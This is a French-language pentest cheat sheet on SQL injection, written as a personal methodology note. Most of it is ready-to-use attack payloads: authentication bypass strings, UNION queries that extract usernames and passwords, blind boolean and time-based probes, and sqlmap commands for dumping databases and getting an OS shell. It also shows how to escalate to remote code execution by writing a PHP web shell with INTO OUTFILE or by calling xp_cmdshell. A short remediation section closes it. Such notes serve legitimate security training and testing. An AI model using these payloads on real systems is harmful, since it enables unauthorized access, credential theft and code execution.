---
technique: "SQL Injection"
os: Web
categorie: Injection
tags: [web, sqli, injection, database, sqlmap]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# SQL Injection (SQLi)

Principe : une entrée utilisateur est insérée **sans filtrage** dans une requête SQL. On modifie la requête pour **contourner une authentification**, **lire des données** (hashes, creds) ou, dans certains cas, **exécuter des commandes**.

---

## 1. Détection
Dans un paramètre (GET, POST, cookie, header), injecte :
```
'        "        `
' OR '1'='1
1' AND '1'='1      (vrai → page normale)
1' AND '1'='2      (faux → page différente)
'; --              (commentaire)
```
Signes : erreur SQL, changement de comportement entre vrai/faux, délai (blind temporel).

---

## 2. Bypass d'authentification
Le classique sur un login :
```sql
' OR 1=1 -- -
admin' -- -
admin') -- -
' OR '1'='1' -- -
```
→ la condition devient toujours vraie, tu passes en tant que premier user (souvent admin).

---

## 3. UNION-based (extraction de données)
Étape 1 — nombre de colonnes :
```sql
' ORDER BY 1 -- -      (incrémente jusqu'à l'erreur)
' UNION SELECT NULL -- -
' UNION SELECT NULL,NULL -- -   (ajoute des NULL jusqu'à ça passe)
```
Étape 2 — colonnes affichées + infos :
```sql
' UNION SELECT 1,2,3 -- -
' UNION SELECT database(),version(),user() -- -
```
Étape 3 — énumérer la base :
```sql
-- Tables
' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=database() -- -
-- Colonnes d'une table
' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='users' -- -
-- Données
' UNION SELECT username,password FROM users -- -
```

---

## 4. Blind SQLi (pas de sortie visible)
**Booléen** (vrai/faux change la page) :
```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' -- -
```
**Temporel** (rien ne change à l'écran → on mesure le temps) :
```sql
' AND IF(1=1,SLEEP(5),0) -- -          (MySQL)
'; IF (1=1) WAITFOR DELAY '0:0:5' --    (MSSQL)
```

---

## 5. sqlmap (automatisation)
```bash
# Depuis une requête capturée dans Burp (fichier req.txt)
sqlmap -r req.txt --batch

# Direct
sqlmap -u "http://cible/page.php?id=1" --dbs           # bases
sqlmap -u "..." -D maBase --tables                      # tables
sqlmap -u "..." -D maBase -T users --dump               # dump
sqlmap -u "..." --os-shell                              # shell si possible
```

---

## 6. De la SQLi vers RCE
- **MySQL** : `... UNION SELECT "<?php system($_GET['c']); ?>" INTO OUTFILE '/var/www/html/sh.php'` (si droits FILE + chemin writable)
- **MSSQL** : `EXEC xp_cmdshell 'whoami'` (si activé)
- Souvent plus simple : **dump les hashes**, crack avec hashcat, et réutilise les creds (SSH, admin panel).

## Pièges
- Adapte la syntaxe de commentaire : `-- -` (espace après), `#`, `/* */` selon le SGBD.
- Le nombre de colonnes du UNION doit **matcher exactement**, avec des types compatibles (mets des NULL).

## Remédiation
- **Requêtes préparées** (paramétrées), jamais de concaténation.
- Validation des entrées, moindre privilège du compte BDD, WAF.
